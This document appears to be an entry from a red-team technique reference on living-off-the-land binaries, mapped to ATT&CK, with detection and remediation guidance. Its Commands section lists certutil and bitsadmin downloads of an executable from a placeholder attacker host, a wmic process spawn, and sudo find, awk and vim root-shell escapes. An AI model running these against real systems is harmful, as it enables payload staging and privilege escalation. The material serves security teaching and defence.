---
id: EXE-LOLBIN-EXECUTION
title: "Living-off-the-Land Binaries (LOLBAS / GTFOBins)"
category: execution
attack: ["T1218", "T1105", "T1197", "T1047", "T1548.003", "T1059"]
platforms: ["windows", "linux"]
tags: ["lolbas", "gtfobins", "lolbin", "certutil"]
tools: ["certutil", "bitsadmin", "wmic", "find", "awk"]
risk: medium
---
# Living-off-the-Land Binaries (LOLBAS / GTFOBins)

> **ATT&CK:** T1218, T1105, T1197, T1047, T1548.003, T1059 · **Category:** Execution · **Platforms:** windows, linux · **OPSEC risk:** medium

## Overview

Living-off-the-land techniques abuse signed, pre-installed OS binaries to download, execute, or escape into a shell without dropping obvious attacker tooling. On Windows this is cataloged by LOLBAS (certutil, bitsadmin, wmic, rundll32, etc.); on Linux by GTFOBins (binaries that spawn shells, often via misconfigured sudo). You use them to blend in with legitimate administration and to bypass naive allowlists that trust OS binaries.

## Commands

```bash
# LOLBAS: abuse certutil as an HTTP downloader (T1105).
certutil -urlcache -split -f http://<LHOST>/<FILE>.exe C:\Windows\Temp\<FILE>.exe
# LOLBAS: stage a file over the Background Intelligent Transfer Service (T1197 BITS Jobs).
bitsadmin /transfer job /download /priority foreground http://<LHOST>/<FILE>.exe C:\Windows\Temp\<FILE>.exe
# LOLBAS: spawn a process via WMI (T1047), breaking the normal parent-child chain.
wmic process call create "cmd.exe /c <CMD>"
# GTFOBins workflow: enumerate which binaries the current user may run as root.
sudo -l
# GTFOBins: if sudo find is permitted, drop into a root shell (T1548.003).
sudo find . -exec /bin/sh \; -quit
# GTFOBins: spawn a shell from awk (useful in restricted-shell escapes).
awk 'BEGIN {system("/bin/sh")}'
# GTFOBins: escape to a shell through sudo-allowed vim.
sudo vim -c ':!/bin/sh'
```

## Detection & OPSEC

Medium-signal because the binaries are signed and often whitelisted, but their abuse has strong signatures. On Windows, hunt on command-line arguments (certutil with `-urlcache`/`-urlfetch`, bitsadmin `/transfer`, wmic `process call create`) via Security 4688/Sysmon 1, and on these binaries making outbound connections (Sysmon EID 3) which is abnormal. BITS transfers are additionally recorded in Microsoft-Windows-Bits-Client/Operational, and `wmic process call create` surfaces in Microsoft-Windows-WMI-Activity/Operational and executes as a wmiprvse.exe-spawned child, breaking the normal parent-child chain. On Linux, auditd execve records the binary and its args, sudo use is logged to /var/log/auth.log (or secure), and a sensitive binary spawning /bin/sh as a child is a clear anomaly. The value to an attacker is blending in, so detection relies on behaviour/arguments rather than file reputation.

## Remediation

Apply WDAC/AppLocker to block or alert on known-abusable LOLBins where not needed, and specifically monitor LOLBAS argument patterns in command-line logging. Alert when certutil/bitsadmin/regsvr32/mshta make network connections, and watch BITS job creation (Bits-Client/Operational) and WMI process creation (WMI-Activity/Operational) for staging and lateral execution. On Linux, enforce least-privilege sudoers (remove wildcard and NOPASSWD entries that map to GTFOBins binaries; review `sudo -l` output across hosts), apply auditd execve rules, and avoid granting sudo to editors/interpreters/pagers. Cross-reference the LOLBAS and GTFOBins projects to prioritise which binaries to restrict, and use EDR behavioural detections for trusted-binary abuse.

## References

- https://lolbas-project.github.io/
- https://gtfobins.github.io/
- https://attack.mitre.org/techniques/T1218/

